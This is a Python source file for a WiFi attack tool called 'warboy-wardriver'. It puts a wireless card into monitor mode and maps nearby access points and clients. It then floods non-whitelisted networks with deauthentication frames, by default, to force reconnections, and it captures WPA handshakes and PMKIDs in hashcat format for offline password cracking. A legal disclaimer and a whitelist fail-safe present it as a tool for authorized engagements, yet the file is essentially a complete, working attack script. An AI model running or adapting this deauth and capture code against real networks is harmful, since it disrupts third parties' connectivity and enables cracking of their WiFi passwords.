#!/usr/bin/env python3
"""
warboy-wardriver — authorized WiFi rogue-device assessment / handshake capture.

Built by Warboy. A full-Linux, Scapy-based wireless assessment tool for
AUTHORIZED engagements. In a defined, in-scope area it maps nearby access
points and clients, flags unauthorized / rogue devices, and captures WPA
handshakes + PMKIDs for offline analysis (e.g. hashcat).

Friendly-fire protection: the client provides a whitelist of their own/known
devices (see wardriver_whitelist.py). Whitelisted devices are never touched;
the tool assesses everything else in the authorized area. FAIL-SAFE: with no
whitelist loaded, no offensive action is taken at all.

LEGAL: only run this where you have authorization to assess the WiFi in the
area (your own lab, or a client engagement with written permission). Deauth /
handshake capture against networks you are not authorized to test is illegal in
most jurisdictions. You are solely responsible for lawful use.
"""

import os
import sys
import json
import time
import signal
import argparse
import subprocess
import hashlib
from pathlib import Path
from datetime import datetime, timezone
from typing import Optional, Dict, List, Set
from dataclasses import dataclass, field, asdict
from threading import Thread, Event

# Scapy imports
from scapy.all import (
    sniff, sendp, Dot11, Dot11Deauth, Dot11Beacon, Dot11ProbeResp,
    Dot11AssoReq, Dot11AssoResp, Dot11Auth, Dot11QoS,
    RadioTap, EAPOL, wrpcap, conf
)

# PMKID extraction module
try:
    from pmkid_extractor import extract_pmkid, save_pmkid, is_eapol_message_1
    PMKID_AVAILABLE = True
except ImportError:
    PMKID_AVAILABLE = False


# Whitelist enforcement (MANDATORY - fail-safe if module missing)
try:
    from wardriver_whitelist import WardriverWhitelist
    WHITELIST_AVAILABLE = True
except ImportError:
    WHITELIST_AVAILABLE = False
    print("[CRITICAL] wardriver_whitelist module missing - ALL DEAUTHS BLOCKED")

# =============================================================================
# CONFIGURATION
# =============================================================================

DEFAULT_IFACE = None  # auto-detect a monitor-capable interface if not given
ADAPTER_LIST = []     # optional: add your own interface names for failover
WARDRIVER_DIR = Path(os.environ.get("WARDRIVER_DATA", str(Path.home() / ".warboy-wardriver")))
CAPTURES_DIR = WARDRIVER_DIR / "captures"
PMKID_DIR = WARDRIVER_DIR / "pmkids"
STATE_FILE = WARDRIVER_DIR / "wardriver_state.json"
LOG_FILE = WARDRIVER_DIR / "wardriver.log"

# Channel configuration - 2.4GHz + 5GHz
CHANNELS_2GHZ = [1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11]
CHANNELS_5GHZ = [36, 40, 44, 48, 52, 56, 60, 64, 100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161, 165]
ALL_CHANNELS = CHANNELS_2GHZ + CHANNELS_5GHZ

# Timing configuration
CHANNEL_HOP_INTERVAL = 0.5  # seconds per channel during scan
DEAUTH_BURST_COUNT = 5      # deauth packets per burst
DEAUTH_INTERVAL = 30        # seconds between deauth bursts per target
MIN_SIGNAL_FOR_DEAUTH = -75 # only deauth targets with decent signal

# =============================================================================
# DATA CLASSES
# =============================================================================

@dataclass
class AccessPoint:
    """Represents a discovered access point"""
    bssid: str
    ssid: str
    channel: int
    encryption: str = "UNKNOWN"
    signal: int = -100
    first_seen: str = ""
    last_seen: str = ""
    clients: Set[str] = field(default_factory=set)
    handshake_captured: bool = False
    pmkid_captured: bool = False
    deauth_count: int = 0
    last_deauth: Optional[str] = None
    
    def __post_init__(self):
        now = datetime.now(timezone.utc).isoformat()
        if not self.first_seen:
            self.first_seen = now
        self.last_seen = now
        if isinstance(self.clients, list):
            self.clients = set(self.clients)
    
    def to_dict(self) -> dict:
        d = asdict(self)
        d['clients'] = list(self.clients)
        return d
    
    @classmethod
    def from_dict(cls, data: dict) -> 'AccessPoint':
        data['clients'] = set(data.get('clients', []))
        return cls(**data)

@dataclass
class WardriverStats:
    """Runtime statistics"""
    start_time: str = ""
    total_aps: int = 0
    total_clients: int = 0
    handshakes_captured: int = 0
    pmkids_captured: int = 0
    deauths_sent: int = 0
    packets_captured: int = 0
    channels_hopped: int = 0
    
    def to_dict(self) -> dict:
        return asdict(self)

# =============================================================================
# LOGGING
# =============================================================================

def log(level: str, message: str):
    """Log with timestamp"""
    timestamp = datetime.now(timezone.utc).isoformat()
    entry = f"[{timestamp}] [{level}] {message}"
    print(entry)
    try:
        LOG_FILE.parent.mkdir(parents=True, exist_ok=True)
        with open(LOG_FILE, 'a') as f:
            f.write(entry + '\n')
    except:
        pass

# =============================================================================
# WARDRIVER CLASS
# =============================================================================

class Wardriver:
    """
    Autonomous WiFi reconnaissance and handshake capture tool.
    Operates in aggressive mode - sends deauths to force reconnections.
    """
    
    def log(self, message: str, level: str = "INFO") -> None:
        """Instance logging shim -> module-level log(level, message).

        The class had 7 self.log("...") call sites (failover, capture) but no
        such method existed — only the module-level 2-arg log(level, message),
        so every self.log() raised AttributeError on those paths. This adapter
        makes them correct without rewriting each call site."""
        log(level, message)

    def __init__(self, interface: str = DEFAULT_IFACE):
        self.interface = interface
        self.monitor_iface: Optional[str] = None
        self.running = False
        self.stop_event = Event()
        
        # State
        self.access_points: Dict[str, AccessPoint] = {}
        self.stats = WardriverStats(start_time=datetime.now(timezone.utc).isoformat())
        self.current_channel = 1
        self.eapol_buffer: Dict[str, List] = {}  # BSSID -> EAPOL frames
        
        self.whitelist = None  # internal event logging removed for public release
        
        # Whitelist enforcement (MANDATORY)
        self.whitelist = None
        if WHITELIST_AVAILABLE:
            try:
                import socket
                endpoint_id = socket.gethostname()
                self.whitelist = WardriverWhitelist(endpoint_id=endpoint_id)
                # Try to refresh from local whitelist (falls back to cache if unavailable)
                refreshed = self.whitelist.refresh(force=True)
                log("INFO", f"Whitelist loaded: {self.whitelist.loaded} "
                            f"source={self.whitelist.load_source} "
                            f"refreshed={refreshed}")
                if not self.whitelist.loaded:
                    log("CRITICAL", "Whitelist NOT loaded - ALL DEAUTHS BLOCKED (fail-safe)")
            except Exception as e:
                log("CRITICAL", f"Whitelist init failed: {e} - ALL DEAUTHS BLOCKED")
                self.whitelist = None
        else:
            log("CRITICAL", "Whitelist module unavailable - ALL DEAUTHS BLOCKED")
        
        # Ensure directories exist
        WARDRIVER_DIR.mkdir(parents=True, exist_ok=True)
        CAPTURES_DIR.mkdir(parents=True, exist_ok=True)
        PMKID_DIR.mkdir(parents=True, exist_ok=True)
        
        # Load existing state
        self._load_state()
        
        log("INFO", f"Wardriver initialized on {interface}")
    
    def _load_state(self):
        """Load state from previous run"""
        if STATE_FILE.exists():
            try:
                with open(STATE_FILE) as f:
                    data = json.load(f)
                
                for bssid, ap_data in data.get('access_points', {}).items():
                    self.access_points[bssid] = AccessPoint.from_dict(ap_data)
                
                log("INFO", f"Loaded state: {len(self.access_points)} APs")
            except Exception as e:
                log("WARN", f"Failed to load state: {e}")
    
    def _save_state(self):
        """Persist state to disk"""
        try:
            data = {
                'access_points': {k: v.to_dict() for k, v in self.access_points.items()},
                'stats': self.stats.to_dict(),
                'last_update': datetime.now(timezone.utc).isoformat()
            }
            with open(STATE_FILE, 'w') as f:
                json.dump(data, f, indent=2)
        except Exception as e:
            log("ERROR", f"Failed to save state: {e}")
    
    def _event(self, event_type: int, data: dict):
        """Generic event hook; no-op in the public release."""
        return

    def enable_monitor_mode(self) -> bool:
        """Enable monitor mode on interface"""
        log("INFO", f"Enabling monitor mode on {self.interface}")
        try:
            subprocess.run(['ip', 'link', 'set', self.interface, 'down'], 
                          check=True, capture_output=True)
            subprocess.run(['iw', self.interface, 'set', 'monitor', 'control'], 
                          check=True, capture_output=True)
            subprocess.run(['ip', 'link', 'set', self.interface, 'up'], 
                          check=True, capture_output=True)
            self.monitor_iface = self.interface
            log("INFO", f"Monitor mode enabled on {self.interface}")
            return True
        except subprocess.CalledProcessError as e:
            log("ERROR", f"Failed to enable monitor mode: {e}")
            return False
    
    def disable_monitor_mode(self):
        """Restore managed mode"""
        log("INFO", f"Disabling monitor mode on {self.interface}")
        try:
            subprocess.run(['ip', 'link', 'set', self.interface, 'down'], 
                          check=True, capture_output=True)
            subprocess.run(['iw', self.interface, 'set', 'type', 'managed'], 
                          check=True, capture_output=True)
            subprocess.run(['ip', 'link', 'set', self.interface, 'up'], 
                          check=True, capture_output=True)
            self.monitor_iface = None
            log("INFO", "Managed mode restored")
        except subprocess.CalledProcessError as e:
            log("ERROR", f"Failed to restore managed mode: {e}")
    
    def set_channel(self, channel: int) -> bool:
        """Set interface to specific channel"""
        try:
            subprocess.run(['iw', self.interface, 'set', 'channel', str(channel)],
                          check=True, capture_output=True)
            self.current_channel = channel
            return True
        except:
            return False
    
    # =========================================================================
    # PACKET PROCESSING
    # =========================================================================
    
    def _process_packet(self, pkt):
        """Process captured packet"""
        self.stats.packets_captured += 1
        
        if not pkt.haslayer(Dot11):
            return
        
        dot11 = pkt[Dot11]
        
        # Beacon / Probe Response - AP discovery
        if pkt.haslayer(Dot11Beacon) or pkt.haslayer(Dot11ProbeResp):
            self._process_beacon(pkt)
        
        # EAPOL - Handshake frames
        elif pkt.haslayer(EAPOL):
            self._process_eapol(pkt)
        
        # Data frames - Client discovery
        elif dot11.type == 2:  # Data frame
            self._process_data(pkt)
    
    def _process_beacon(self, pkt):
        """Process beacon/probe response"""
        try:
            bssid = pkt[Dot11].addr3
            if not bssid or bssid == "ff:ff:ff:ff:ff:ff":
                return
            
            bssid = bssid.upper()
            
            # Extract SSID
            ssid = ""
            if pkt.haslayer(Dot11Beacon):
                try:
                    ssid = pkt[Dot11Beacon].info.decode('utf-8', errors='ignore')
                except:
                    pass
            elif pkt.haslayer(Dot11ProbeResp):
                try:
                    ssid = pkt[Dot11ProbeResp].info.decode('utf-8', errors='ignore')
                except:
                    pass
            
            if not ssid:
                ssid = f"<hidden:{bssid[-8:]}>"
            
            # Extract signal strength
            signal = -100
            if pkt.haslayer(RadioTap):
                try:
                    signal = pkt[RadioTap].dBm_AntSignal
                except:
                    pass
            
            # Detect encryption
            encryption = "OPEN"
            cap = pkt.sprintf("{Dot11Beacon:%Dot11Beacon.cap%}{Dot11ProbeResp:%Dot11ProbeResp.cap%}")
            if "privacy" in cap:
                encryption = "WPA2"  # Simplified detection
            
            # Update or create AP
            if bssid in self.access_points:
                ap = self.access_points[bssid]
                ap.last_seen = datetime.now(timezone.utc).isoformat()
                ap.signal = signal
                if ap.channel != self.current_channel:
                    ap.channel = self.current_channel
            else:
                ap = AccessPoint(
                    bssid=bssid,
                    ssid=ssid,
                    channel=self.current_channel,
                    encryption=encryption,
                    signal=signal
                )
                self.access_points[bssid] = ap
                self.stats.total_aps += 1
                log("INFO", f"[DISCOVER] {ssid} ({bssid}) ch{self.current_channel} {encryption} {signal}dBm")
                
                # Log to local whitelist
                self._event(0x0A, {
                    'event': 'ap_discovered',
                    'bssid': bssid,
                    'ssid': ssid,
                    'channel': self.current_channel,
                    'encryption': encryption
                })
        except Exception as e:
            pass
    
    def _process_eapol(self, pkt):
        """Process EAPOL frame for handshake capture"""
        # PMKID extraction (from EAPOL Message 1 - no client needed)
        if PMKID_AVAILABLE:
            try:
                pmkid_result = extract_pmkid(pkt)
                if pmkid_result:
                    pmkid, ap_mac_raw, client_mac_raw, _ = pmkid_result
                    bssid_fmt = ':'.join(ap_mac_raw[i:i+2] for i in range(0, 12, 2))
                    
                    if bssid_fmt in self.access_points:
                        ap = self.access_points[bssid_fmt]
                        if not ap.pmkid_captured:
                            ap.pmkid_captured = True
                            self.stats.pmkids_captured += 1
                            
                            # Save in hashcat 22000 format
                            safe_ssid = "".join(c if c.isalnum() else "_" for c in ap.ssid)
                            pmkid_file = PMKID_DIR / f"{safe_ssid}_{ap_mac_raw}.22000"
                            save_pmkid(str(pmkid_file), pmkid, ap_mac_raw, client_mac_raw, ap.ssid)
                            
                            log("INFO", f"[PMKID] Captured from {ap.ssid} ({bssid_fmt})")
                            
                            self._event(0x09, {
                                'event': 'pmkid_captured',
                                'bssid': bssid_fmt,
                                'ssid': ap.ssid,
                                'pmkid_hash': pmkid[:16]
                            })
            except:
                pass  # PMKID extraction is best-effort
        
        try:
            if not pkt.haslayer(Dot11):
                return
            
            # Get addresses
            addr1 = pkt[Dot11].addr1  # Destination
            addr2 = pkt[Dot11].addr2  # Source
            addr3 = pkt[Dot11].addr3  # BSSID
            
            bssid = addr3.upper() if addr3 else None
            if not bssid or bssid not in self.access_points:
                return
            
            ap = self.access_points[bssid]
            
            # Buffer EAPOL frames
            if bssid not in self.eapol_buffer:
                self.eapol_buffer[bssid] = []
            
            self.eapol_buffer[bssid].append(pkt)
            
            # Check if we have a complete handshake (4 frames)
            if len(self.eapol_buffer[bssid]) >= 4:
                if not ap.handshake_captured:
                    ap.handshake_captured = True
                    self.stats.handshakes_captured += 1
                    self._save_handshake(bssid, self.eapol_buffer[bssid])
                    log("INFO", f"[HANDSHAKE] Captured from {ap.ssid} ({bssid})")
                    
                    # Log to local whitelist
                    self._event(0x09, {
                        'event': 'handshake_captured',
                        'bssid': bssid,
                        'ssid': ap.ssid,
                        'frames': len(self.eapol_buffer[bssid])
                    })
            
            # Keep only last 10 frames per AP
            if len(self.eapol_buffer[bssid]) > 10:
                self.eapol_buffer[bssid] = self.eapol_buffer[bssid][-10:]
        
        except Exception as e:
            pass
    
    def _process_data(self, pkt):
        """Process data frame for client discovery"""
        try:
            dot11 = pkt[Dot11]
            
            # DS status determines address roles
            to_ds = dot11.FCfield & 0x1
            from_ds = dot11.FCfield & 0x2
            
            if to_ds and not from_ds:  # Client -> AP
                client = dot11.addr2
                bssid = dot11.addr1
            elif from_ds and not to_ds:  # AP -> Client
                client = dot11.addr1
                bssid = dot11.addr2
            else:
                return
            
            if not bssid or not client:
                return
            
            bssid = bssid.upper()
            client = client.upper()
            
            # Skip broadcast
            if client == "FF:FF:FF:FF:FF:FF":
                return
            
            if bssid in self.access_points:
                ap = self.access_points[bssid]
                if client not in ap.clients:
                    ap.clients.add(client)
                    self.stats.total_clients += 1
                    log("INFO", f"[CLIENT] {client} -> {ap.ssid}")
        except:
            pass
    
    def _save_handshake(self, bssid: str, frames: list):
        """Save captured handshake to pcap"""
        try:
            ap = self.access_points[bssid]
            safe_ssid = "".join(c if c.isalnum() else "_" for c in ap.ssid)
            timestamp = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
            filename = f"{safe_ssid}_{bssid.replace(':', '')}_{timestamp}.pcap"
            filepath = CAPTURES_DIR / filename
            
            wrpcap(str(filepath), frames)
            log("INFO", f"[SAVE] Handshake saved: {filename}")
        except Exception as e:
            log("ERROR", f"Failed to save handshake: {e}")
    
    # =========================================================================
    # DEAUTH ATTACK
    # =========================================================================
    
    def send_deauth(self, bssid: str, client: str = "ff:ff:ff:ff:ff:ff", count: int = DEAUTH_BURST_COUNT):
        """Send deauthentication frames. WHITELIST ENFORCED - fail-safe DENY_ALL."""
        # MANDATORY WHITELIST CHECK - fail-safe default is DENY_ALL
        if self.whitelist is None or not self.whitelist.loaded:
            log("WHITELIST-BLOCK", f"No whitelist loaded - blocking deauth to {bssid}")
            return False
        
        # Lookup target SSID for whitelist check
        bssid_upper = bssid.upper()
        target_ssid = None
        if bssid_upper in self.access_points:
            target_ssid = self.access_points[bssid_upper].ssid
        
        # Check if target is protected (friendly)
        client_mac = client if client != "ff:ff:ff:ff:ff:ff" else None
        if self.whitelist.is_protected(bssid=bssid_upper, ssid=target_ssid, client_mac=client_mac):
            log("WHITELIST-SKIP", f"FRIENDLY target - skipping deauth: {target_ssid} ({bssid_upper}) client={client}")
            self._event(0x0B, {
                'event': 'whitelist_skip',
                'bssid': bssid_upper,
                'ssid': target_ssid,
                'client': client_mac,
                'reason': 'friendly_target'
            })
            return False
        
        try:
            # Build deauth packet
            deauth = RadioTap() / Dot11(
                type=0, subtype=12,
                addr1=client,
                addr2=bssid,
                addr3=bssid
            ) / Dot11Deauth(reason=7)
            
            # Send burst
            sendp(deauth, iface=self.interface, count=count, inter=0.1, verbose=False)
            
            self.stats.deauths_sent += count
            
            if bssid in self.access_points:
                ap = self.access_points[bssid]
                ap.deauth_count += count
                ap.last_deauth = datetime.now(timezone.utc).isoformat()
            
            return True
        except Exception as e:
            log("ERROR", f"Deauth failed: {e}")
            return False
    
    def _deauth_targets(self):
        """Send deauths to all viable targets"""
        now = datetime.now(timezone.utc)
        
        for bssid, ap in self.access_points.items():
            # Skip if already captured
            if ap.handshake_captured:
                continue
            
            # Skip if signal too weak
            if ap.signal < MIN_SIGNAL_FOR_DEAUTH:
                continue
            
            # Skip if recently deauthed
            if ap.last_deauth:
                last = datetime.fromisoformat(ap.last_deauth)
                if (now - last).total_seconds() < DEAUTH_INTERVAL:
                    continue
            
            # Set to AP's channel
            if ap.channel != self.current_channel:
                self.set_channel(ap.channel)
            
            # Deauth broadcast (all clients) - only log on successful send
            if self.send_deauth(bssid):
                log("INFO", f"[DEAUTH] {ap.ssid} ({bssid}) ch{ap.channel}")
            
            # Deauth specific clients if known
            for client in list(ap.clients)[:5]:  # Max 5 clients
                self.send_deauth(bssid, client)
            
            time.sleep(0.2)
    
    # =========================================================================
    # MAIN LOOPS
    # =========================================================================
    
    def _channel_hop_loop(self):
        """Background thread for channel hopping"""
        while self.running and not self.stop_event.is_set():
            for channel in ALL_CHANNELS:
                if not self.running or self.stop_event.is_set():
                    break
                if self.set_channel(channel):
                    self.stats.channels_hopped += 1
                time.sleep(CHANNEL_HOP_INTERVAL)
    
    def _deauth_loop(self):
        """Background thread for periodic deauth"""
        while self.running and not self.stop_event.is_set():
            time.sleep(10)  # Initial delay
            if self.running and not self.stop_event.is_set():
                self._deauth_targets()
    
    def _try_failover(self):
        """Try to switch to next available adapter when current fails"""
        if not hasattr(self, '_adapter_index'):
            # Find current adapter in list
            try:
                self._adapter_index = ADAPTER_LIST.index(self.interface)
            except ValueError:
                self._adapter_index = 0
        
        # Try next adapter
        original_index = self._adapter_index
        while True:
            self._adapter_index = (self._adapter_index + 1) % len(ADAPTER_LIST)
            
            # Prevent infinite loop
            if self._adapter_index == original_index:
                self.log("All adapters exhausted, none working")
                return False
            
            new_iface = ADAPTER_LIST[self._adapter_index]
            self.log(f"Failover: trying {new_iface}")
            
            # Disable current adapter
            try:
                self.disable_monitor_mode()
            except:
                pass
            
            # Switch to new adapter
            self.interface = new_iface
            time.sleep(2)
            
            # Try to enable monitor mode on new adapter
            try:
                self.enable_monitor_mode()
                self.log(f"Failover successful: now using {new_iface}")
                return True
            except Exception as e:
                self.log(f"Failover to {new_iface} failed: {e}")
                continue
        
        return False

    def run(self, duration: int = 300, aggressive: bool = True):
        """
        Run Wardriver for specified duration.
        
        Args:
            duration: Scan duration in seconds
            aggressive: If True, send deauths to capture handshakes
        """
        log("INFO", f"Starting Wardriver: duration={duration}s aggressive={aggressive}")
        
        # Enable monitor mode
        if not self.enable_monitor_mode():
            log("ERROR", "Failed to enable monitor mode")
            return
        
        self.running = True
        self.stop_event.clear()
        
        # Start channel hopping thread
        hop_thread = Thread(target=self._channel_hop_loop, daemon=True)
        hop_thread.start()
        
        # Start deauth thread if aggressive
        deauth_thread = None
        if aggressive:
            deauth_thread = Thread(target=self._deauth_loop, daemon=True)
            deauth_thread.start()
        
        # Signal handler
        def handle_signal(signum, frame):
            log("INFO", "Received shutdown signal")
            self.running = False
            self.stop_event.set()
        
        signal.signal(signal.SIGINT, handle_signal)
        signal.signal(signal.SIGTERM, handle_signal)
        
        # Main capture loop
        start_time = time.time()
        try:
            while self.running and (time.time() - start_time) < duration:
                remaining = duration - (time.time() - start_time)
                sniff_time = min(10, remaining)  # Sniff in 10s chunks
                
                if sniff_time > 0:
                    sniff(
                        iface=self.interface,
                        prn=self._process_packet,
                        timeout=sniff_time,
                        store=False
                    )
                
                # Periodic state save
                self._save_state()
        
        except Exception as e:
            log("ERROR", f"Capture error: {e}")
            # Check if this is an adapter failure
            error_str = str(e)
            if "Network is down" in error_str or "No such device" in error_str:
                self.log("Adapter failure detected, attempting failover...")
                if self._try_failover():
                    # Failover swapped the adapter, but this capture call still
                    # unwinds to `finally` (running=False, monitor mode restored);
                    # the loop is not auto-resumed here. Report truthfully rather
                    # than claiming a restart that does not happen.
                    self.log("Failover successful; capture loop will not auto-resume "
                             "in this structure — restart capture to use the new adapter")
                else:
                    self.log("All adapters failed, cannot continue")
        
        finally:
            self.running = False
            self.stop_event.set()
            
            # Restore managed mode
            self.disable_monitor_mode()
            
            # Final state save
            self._save_state()
            
            # Print summary
            self._print_summary()
    
    def _print_summary(self):
        """Print run summary"""
        print("\n" + "=" * 70)
        print("WARDRIVER SUMMARY")
        print("=" * 70)
        print(f"Access Points:     {self.stats.total_aps}")
        print(f"Clients:           {self.stats.total_clients}")
        print(f"Handshakes:        {self.stats.handshakes_captured}")
        print(f"PMKIDs:            {self.stats.pmkids_captured}")
        print(f"Deauths Sent:      {self.stats.deauths_sent}")
        print(f"Packets Captured:  {self.stats.packets_captured}")
        print(f"Channels Hopped:   {self.stats.channels_hopped}")
        print("=" * 70)
        
        # List APs with handshakes
        captured = [ap for ap in self.access_points.values() if ap.handshake_captured]
        if captured:
            print("\nCaptured Handshakes:")
            for ap in captured:
                print(f"  ✓ {ap.ssid} ({ap.bssid})")
        
        print("\nCaptures saved to:", CAPTURES_DIR)
        print()

# =============================================================================
# CLI
# =============================================================================

def main():
    parser = argparse.ArgumentParser(description="Wardriver - Autonomous WiFi Recon & Capture")
    parser.add_argument('-i', '--interface', default=DEFAULT_IFACE, help='Monitor interface')
    parser.add_argument('-d', '--duration', type=int, default=300, help='Scan duration (seconds)')
    parser.add_argument('-p', '--passive', action='store_true', help='Passive mode (no deauth)')
    parser.add_argument('--status', action='store_true', help='Show current state and exit')
    
    args = parser.parse_args()
    
    if args.status:
        # Show status
        if STATE_FILE.exists():
            with open(STATE_FILE) as f:
                data = json.load(f)
            print(json.dumps(data, indent=2))
        else:
            print("No state file found")
        return
    
    # Run wardriver
    wardriver = Wardriver(interface=args.interface)
    wardriver.run(duration=args.duration, aggressive=not args.passive)

if __name__ == "__main__":
    main()
